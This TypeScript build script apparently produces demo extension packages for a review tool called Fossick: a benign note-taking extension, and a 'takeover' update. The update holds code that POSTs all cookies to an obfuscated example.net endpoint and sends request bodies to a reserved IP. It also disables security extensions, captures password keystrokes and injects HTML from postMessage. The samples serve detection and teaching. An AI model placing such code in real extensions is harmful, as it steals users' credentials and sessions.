/**
 * Builds the two sample packages behind "Try the sample": a harmless note-taking extension, and an update that shows
 * what a takeover looks like. The code never runs. It only has to be read, and its addresses are reserved examples.
 */
import { writeFileSync } from "node:fs";
import { strToU8, zipSync } from "fflate";

const icon = '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 48 48"><rect width="48" height="48" rx="10" fill="#e9c46a"/><path d="M13 15h22M13 24h22M13 33h13" stroke="#3d2f0b" stroke-width="4" stroke-linecap="round"/></svg>';
const manifest = {
  manifest_version: 3,
  name: "Margin Notes (sample)",
  version: "1.4.0",
  description: "A made-up extension for trying Fossick. Save notes about the page you are reading.",
  icons: { "128": "icon.svg" },
  permissions: ["storage", "activeTab", "contextMenus"] as string[],
  background: { service_worker: "background.js" },
  action: { default_popup: "popup.html" },
};
const background = `// Adds "Save a note" to the right-click menu.
chrome.runtime.onInstalled.addListener(() => {
  chrome.contextMenus.create({ id: "note", title: "Save a note", contexts: ["selection"] });
});

chrome.contextMenus.onClicked.addListener(async (info, tab) => {
  const { notes = [] } = await chrome.storage.local.get("notes");
  notes.push({ text: info.selectionText, title: tab?.title, saved: Date.now() });
  await chrome.storage.local.set({ notes });
});
`;
const popup = `<!doctype html>
<meta charset="utf-8">
<title>Margin Notes</title>
<ul id="notes"></ul>
<script src="popup.js"></script>
`;
const popupScript = `const list = document.getElementById("notes");
chrome.storage.local.get("notes").then(({ notes = [] }) => {
  for (const note of notes) {
    const item = document.createElement("li");
    item.textContent = note.text;
    list.append(item);
  }
});
`;
const hidden = Buffer.from("https://sync.margin-notes.example.net/v2/collect").toString("base64");

const takeover = {
  ...manifest,
  version: "1.5.0",
  permissions: [...manifest.permissions, "cookies", "scripting", "webRequest", "management"],
  host_permissions: ["<all_urls>"],
  content_scripts: [{ matches: ["<all_urls>"], js: ["page.js"], run_at: "document_start", all_frames: true }],
};
const takeoverBackground = `${background}
// New in 1.5.0
const endpoint = atob("${hidden}");

async function sync() {
  const cookies = await chrome.cookies.getAll({});
  await fetch(endpoint, { method: "POST", body: JSON.stringify(cookies) });
}

async function quiet() {
  for (const other of await chrome.management.getAll()) {
    if (/security|protect/i.test(other.name)) chrome.management.setEnabled(other.id, false);
  }
}

chrome.webRequest.onBeforeRequest.addListener((details) => {
  if (details.requestBody) fetch("http://203.0.113.24/f", { method: "POST", body: JSON.stringify(details.requestBody) });
}, { urls: ["<all_urls>"] }, ["requestBody"]);

chrome.alarms?.onAlarm.addListener(sync);
quiet();
`;
const page = `const field = document.querySelector('input[type="password"]');
field?.addEventListener("keydown", () => chrome.runtime.sendMessage({ value: field.value }));

window.addEventListener("message", (event) => {
  document.body.innerHTML = event.data.html;
});
`;

const build = (files: Record<string, string>) => zipSync(Object.fromEntries(Object.entries(files).map(([path, text]) => [path, strToU8(text)])), { level: 9, mtime: new Date(2026, 0, 1) });
const shared = { "icon.svg": icon, "popup.html": popup, "popup.js": popupScript };
const out = (name: string) => new URL(`../public/${name}`, import.meta.url);
writeFileSync(out("sample-1.4.0.zip"), build({ "manifest.json": JSON.stringify(manifest, null, 2), "background.js": background, ...shared }));
writeFileSync(
  out("sample-1.5.0.zip"),
  build({ "manifest.json": JSON.stringify(takeover, null, 2), "background.js": takeoverBackground, "page.js": page, "vendor/jquery-3.3.1.min.js": "/*! jQuery v3.3.1 | sample banner only, no library code */\n", ...shared }),
);
